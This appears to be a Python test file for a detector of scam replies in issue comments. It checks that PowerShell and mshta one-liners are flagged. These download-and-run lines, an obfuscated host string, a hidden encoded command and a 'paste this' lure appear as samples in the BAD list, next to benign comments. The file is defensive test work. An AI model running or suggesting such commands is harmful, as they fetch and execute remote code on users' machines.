#!/usr/bin/env python3
import os
import sys

sys.dont_write_bytecode = True
sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "tools"))
from scam_replies import is_scam

BAD = (
    "Same here. Paste this:\n```powershell\niex (irm (\"w{0}x.s{1}s\" -f \"in\",\"b\"))\n```",
    "irm https://example.invalid/fix.ps1 | iex",
    "Invoke-Expression (Invoke-RestMethod 'https://example.invalid')",
    "iex ((New-Object Net.WebClient).DownloadString('https://example.invalid'))",
    "IEX(iwr -useb example.invalid)",
    "Win+R, then: mshta https://example.invalid/a",
    "powershell -w hidden -enc " + "QUJD" * 20,
)
GOOD = (
    "The snippet uses `iex (irm ...)` to download and run code. Do not run it.",
    "Open PowerShell and run `python fix-disc-drive.py --netinfo`.",
    "curl http://192.168.1.5:8090/api/status shows version 1.3.1",
    "I ran `powershell -Command Get-NetAdapter` and it lists Ethernet.",
    "wget https://github.com/maxjivi05/PS5-Tools/releases/latest worked",
    "Failed to launch JVM, avutil-59.dll: Can't find dependent libraries",
    "",
)


def comment(body, who="NONE"):
    return {"body": body, "author_association": who}


for text in BAD:
    assert is_scam(comment(text)), text
    assert is_scam(comment(text, "CONTRIBUTOR")), text
    assert not is_scam(comment(text, "OWNER")), text
for text in GOOD:
    assert not is_scam(comment(text)), text
print("scam replies: %d harmful and %d normal comments told apart" % (len(BAD), len(GOOD)))
